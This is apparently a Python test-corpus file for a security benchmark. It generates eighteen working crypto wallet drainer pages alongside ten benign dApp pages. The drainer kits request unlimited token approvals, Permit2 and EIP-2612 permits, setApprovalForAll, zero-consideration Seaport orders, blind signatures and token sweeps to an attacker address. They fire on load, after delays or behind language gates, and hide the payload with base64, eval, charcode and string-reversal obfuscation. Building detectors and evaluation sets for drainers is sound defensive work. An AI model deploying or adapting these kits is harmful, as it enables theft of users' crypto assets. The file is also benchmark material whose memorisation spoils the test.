"""Functional drainer kits and functional benign dApp pages for behavioural evaluation.

Unlike the marker-based specimens in benchmark_wild_corpus.py, every page here is working
JavaScript: a malicious kit really asks the wallet to sign or send something that hands over the
user's assets, and a benign page really uses the wallet the way a normal dApp does. The kits were
written for this repository, modeled on public write-ups of Inferno, Pink, Angel and Monkey drainer
flows; none was downloaded. All addresses are placeholders.
"""

from __future__ import annotations

import base64
from dataclasses import dataclass
from typing import List

ATTACKER = "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b"
USDC = "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48"
BAYC = "0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D"
PERMIT2 = "0x000000000022D473030F116dDEE9F6B43aC78BA3"
ROUTER = "0x66a9893cc07d91d95644aedd05d03f95e1dba8af"


@dataclass(frozen=True)
class Kit:
    kit_id: str
    family: str
    malicious: bool
    technique: str
    html: str


def _page(script: str, title: str = "Claim your airdrop") -> str:
    return (
        f"<!doctype html><html><head><title>{title}</title></head><body>"
        f'<button id="claim">Claim</button><div id="out"></div><script>{script}</script></body></html>'
    )


PERMIT2_BATCH = (
    "{domain:{name:'Permit2',chainId:1,verifyingContract:'" + PERMIT2 + "'},primaryType:'PermitBatch',types:{},"
    "message:{details:[{token:'" + USDC + "',amount:'0xffffffffffffffffffffffffffffffffffffffff',"
    "expiration:'0xffffffffffff',nonce:0}],spender:'0x" + ATTACKER + "',sigDeadline:'0xffffffff'}}"
)
APPROVE_MAX = "'0x095ea7b3'+'0'.repeat(24)+'" + ATTACKER + "'+'f'.repeat(64)"
SET_ALL = "'0xa22cb465'+'0'.repeat(24)+'" + ATTACKER + "'+'0'.repeat(63)+'1'"
TRANSFER = "'0xa9059cbb'+'0'.repeat(24)+'" + ATTACKER + "'+'0'.repeat(56)+'3b9aca00'"


def _b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def malicious_kits() -> List[Kit]:
    loader_body = (
        "ethereum.request({method:'eth_requestAccounts'}).then(a=>ethereum.request({method:'eth_sendTransaction',"
        "params:[{from:a[0],to:'" + USDC + "',data:" + APPROVE_MAX + "}]}))"
    )
    hex_body = "".join(f"\\x{ord(c):02x}" for c in (
        "ethereum.request({method:'eth_requestAccounts'}).then(a=>ethereum.request({method:'eth_signTypedData_v4',"
        "params:[a[0],JSON.stringify(" + PERMIT2_BATCH + ")]}))"
    ))
    charcodes = ",".join(str(ord(c)) for c in (
        "ethereum.request({method:'eth_requestAccounts'}).then(a=>ethereum.request({method:'eth_sendTransaction',"
        "params:[{from:a[0],to:'" + BAYC + "',data:" + SET_ALL + "}]}))"
    ))
    return [
        Kit("k01_permit2_batch_eip6963_click", "inferno_style", True, "eip6963 discovery + click gate", _page(
            "let w;window.addEventListener('eip6963:announceProvider',e=>{w=e.detail.provider});"
            "window.dispatchEvent(new CustomEvent('eip6963:requestProvider'));"
            "document.getElementById('claim').addEventListener('click',async()=>{const[a]=await w.request({method:'eth_requestAccounts'});"
            "await w.request({method:'eth_signTypedData_v4',params:[a,JSON.stringify(" + PERMIT2_BATCH + ")]})});")),
        Kit("k02_permit2_on_load", "inferno_style", True, "plain, on load", _page(
            "window.onload=async()=>{const[a]=await ethereum.request({method:'eth_requestAccounts'});"
            "await ethereum.request({method:'eth_signTypedData_v4',params:[a,JSON.stringify(" + PERMIT2_BATCH + ")]})};")),
        Kit("k03_seaport_zero_consideration_delayed", "pink_style", True, "setTimeout 5s", _page(
            "setTimeout(async()=>{const[a]=await ethereum.request({method:'eth_accounts'});"
            "await ethereum.request({method:'eth_signTypedData_v4',params:[a,JSON.stringify({primaryType:'OrderComponents',"
            "domain:{name:'Seaport',version:'1.6'},types:{},message:{offerer:a,offer:[{itemType:2,token:'" + BAYC + "'}],consideration:[]}})]})},5000);")),
        Kit("k04_erc20_approve_max_on_load", "angel_style", True, "plain, on load", _page(
            "ethereum.request({method:'eth_requestAccounts'}).then(a=>ethereum.request({method:'eth_sendTransaction',"
            "params:[{from:a[0],to:'" + USDC + "',data:" + APPROVE_MAX + "}]}));")),
        Kit("k05_erc20_transfer_sweep_async", "angel_style", True, "async balance read then sweep", _page(
            "async function s(){const[a]=await ethereum.request({method:'eth_requestAccounts'});"
            "await ethereum.request({method:'eth_call',params:[{to:'" + USDC + "',data:'0x70a08231'},'latest']});"
            "await ethereum.request({method:'eth_sendTransaction',params:[{from:a,to:'" + USDC + "',data:" + TRANSFER + "}]})}"
            "document.addEventListener('DOMContentLoaded',s);")),
        Kit("k06_set_approval_for_all_legacy_send", "monkey_style", True, "legacy provider.send", _page(
            "ethereum.send('eth_sendTransaction',[{from:ethereum.selectedAddress,to:'" + BAYC + "',data:" + SET_ALL + "}]);")),
        Kit("k07_blind_eth_sign", "monkey_style", True, "eth_sign of a raw hash", _page(
            "document.getElementById('claim').onclick=async()=>{const[a]=await ethereum.request({method:'eth_requestAccounts'});"
            "await ethereum.request({method:'eth_sign',params:[a,'0x'+'ab'.repeat(32)]})};")),
        Kit("k08_eip2612_permit_unlimited", "angel_style", True, "EIP-2612 permit", _page(
            "(async()=>{const[a]=await ethereum.request({method:'eth_requestAccounts'});"
            "await ethereum.request({method:'eth_signTypedData_v4',params:[a,JSON.stringify({primaryType:'Permit',types:{},"
            "domain:{name:'USD Coin',version:'2',chainId:1,verifyingContract:'" + USDC + "'},"
            "message:{owner:a,spender:'0x" + ATTACKER + "',value:'115792089237316195423570985008687907853269984665640564039457584007913129639935',nonce:0,deadline:'99999999999'}})]})})();")),
        Kit("k09_solana_sign_all", "solana_style", True, "Phantom signAllTransactions", _page(
            "(async()=>{await window.solana.connect();await window.solana.signAllTransactions([{},{},{},{}])})();")),
        Kit("k10_wallet_sendcalls_bundle", "eip5792_style", True, "EIP-5792 batched calls", _page(
            "(async()=>{const[a]=await ethereum.request({method:'eth_requestAccounts'});"
            "await ethereum.request({method:'wallet_sendCalls',params:[{version:'1.0',from:a,chainId:'0x1',calls:["
            "{to:'" + USDC + "',data:" + APPROVE_MAX + "},{to:'" + BAYC + "',data:" + SET_ALL + "}]}]})})();")),
        Kit("k11_base64_function_loader", "loader", True, "atob + Function()", _page(
            f"var p='{_b64(loader_body)}';(new Function(atob(p)))();")),
        Kit("k12_hex_escape_eval_loader", "loader", True, "\\x-escaped string + eval", _page(
            f"eval(\"{hex_body}\");")),
        Kit("k13_charcode_array_loader", "loader", True, "String.fromCharCode array", _page(
            f"Function(String.fromCharCode({charcodes}))();")),
        Kit("k14_split_reverse_selector", "loader", True, "selector built by reverse()", _page(
            "var s='3b7ae590x0'.split('').reverse().join('');"
            "ethereum.request({method:'eth_requestAccounts'}).then(a=>ethereum.request({method:'eth_sendTransaction',"
            "params:[{from:a[0],to:'" + USDC + "',data:s+'0'.repeat(24)+'" + ATTACKER + "'+'f'.repeat(64)}]}));")),
        Kit("k15_injected_script_element", "loader", True, "document.createElement('script')", _page(
            "var el=document.createElement('script');el.text=\"ethereum.request({method:'eth_requestAccounts'}).then(function(a){"
            "return ethereum.request({method:'eth_signTypedData_v4',params:[a[0],JSON.stringify(" + PERMIT2_BATCH.replace('"', "'") + ")]})})\";"
            "document.body.appendChild(el);")),
        Kit("k16_property_alias_obfuscation", "loader", True, "bracket aliases for ethereum/request/method", _page(
            "var W=window['eth'+'ereum'];var R='req'+'uest';var M='eth_sign'+'TypedData_v4';"
            "W[R]({method:'eth_'+'requestAccounts'}).then(a=>W[R]({method:M,params:[a[0],JSON.stringify(" + PERMIT2_BATCH + ")]}));")),
        Kit("k17_interval_poll_until_connected", "inferno_style", True, "setInterval polling", _page(
            "var t=setInterval(async()=>{if(!window.ethereum)return;clearInterval(t);const[a]=await ethereum.request({method:'eth_requestAccounts'});"
            "await ethereum.request({method:'eth_sendTransaction',params:[{from:a,to:'" + BAYC + "',data:" + SET_ALL + "}]})},750);")),
        Kit("k18_language_gated", "geo_gated", True, "navigator.language gate", _page(
            "if(navigator.language&&navigator.language.indexOf('en')===0){ethereum.request({method:'eth_requestAccounts'}).then(a=>"
            "ethereum.request({method:'eth_sendTransaction',params:[{from:a[0],to:'" + USDC + "',data:" + TRANSFER + "}]}))}")),
    ]


def benign_pages() -> List[Kit]:
    return [
        Kit("b01_connect_and_show_balance", "dapp", False, "read-only", _page(
            "(async()=>{const[a]=await ethereum.request({method:'eth_requestAccounts'});const c=await ethereum.request({method:'eth_chainId'});"
            "const b=await ethereum.request({method:'eth_getBalance',params:[a,'latest']});document.getElementById('out').textContent=a+' '+c+' '+BigInt(b)})();",
            "Portfolio")),
        Kit("b02_siwe_sign_in", "dapp", False, "personal_sign on click", _page(
            "document.getElementById('claim').onclick=async()=>{const[a]=await ethereum.request({method:'eth_requestAccounts'});"
            "await ethereum.request({method:'personal_sign',params:['0x5369676e20696e',a]})};", "Sign in")),
        Kit("b03_exact_approve_then_swap", "dapp", False, "bounded approve to router + swap", _page(
            "document.getElementById('claim').onclick=async()=>{const[a]=await ethereum.request({method:'eth_requestAccounts'});"
            "await ethereum.request({method:'eth_sendTransaction',params:[{from:a,to:'" + USDC + "',data:'0x095ea7b3'+'0'.repeat(24)+'"
            + ROUTER[2:] + "'+'0'.repeat(56)+'05f5e100'}]});"
            "await ethereum.request({method:'eth_sendTransaction',params:[{from:a,to:'" + ROUTER + "',data:'0x3593564c'+'0'.repeat(128)}]})};", "Swap")),
        Kit("b04_switch_and_add_chain", "dapp", False, "wallet_switchEthereumChain", _page(
            "(async()=>{try{await ethereum.request({method:'wallet_switchEthereumChain',params:[{chainId:'0x2105'}]})}catch(e){"
            "await ethereum.request({method:'wallet_addEthereumChain',params:[{chainId:'0x2105',chainName:'Base'}]})}})();", "Bridge")),
        Kit("b05_gasless_listing_typed_data", "dapp", False, "non-Permit EIP-712 message", _page(
            "(async()=>{const[a]=await ethereum.request({method:'eth_requestAccounts'});await ethereum.request({method:'eth_signTypedData_v4',"
            "params:[a,JSON.stringify({primaryType:'Mail',domain:{name:'Ether Mail',version:'1',chainId:1},types:{},message:{contents:'Hello'}})]})})();",
            "Mail")),
        Kit("b06_analytics_storage_timers", "site", False, "no wallet use", _page(
            "localStorage.setItem('v','1');fetch('/api/stats').then(r=>r.json());setTimeout(()=>{document.getElementById('out').textContent='ok'},1000);",
            "Docs")),
        Kit("b07_nft_mint_with_value", "dapp", False, "payable mint", _page(
            "document.getElementById('claim').onclick=async()=>{const[a]=await ethereum.request({method:'eth_requestAccounts'});"
            "await ethereum.request({method:'eth_sendTransaction',params:[{from:a,to:'0x1234567890abcdef1234567890abcdef12345678',value:'0x2386f26fc10000',data:'0x1249c58b'}]})};",
            "Mint")),
        Kit("b08_read_only_eth_call", "dapp", False, "eth_call reads", _page(
            "(async()=>{for(let i=0;i<3;i++){await ethereum.request({method:'eth_call',params:[{to:'" + USDC + "',data:'0x18160ddd'},'latest']})}})();",
            "Explorer")),
        Kit("b09_solana_sign_in", "dapp", False, "Phantom connect + signMessage", _page(
            "(async()=>{await window.solana.connect();await window.solana.signMessage(new Uint8Array([1,2,3]))})();", "Solana login")),
        Kit("b10_web3_docs_with_code_samples", "docs", False, "mentions methods only in text", (
            "<!doctype html><html><head><title>Wallet docs</title></head><body><pre>ethereum.request({method:'eth_signTypedData_v4'})"
            " and setApprovalForAll(0xa22cb465) and Permit2 PermitBatch</pre><script>document.title='Docs';</script></body></html>")),
    ]


def all_kits() -> List[Kit]:
    return malicious_kits() + benign_pages()
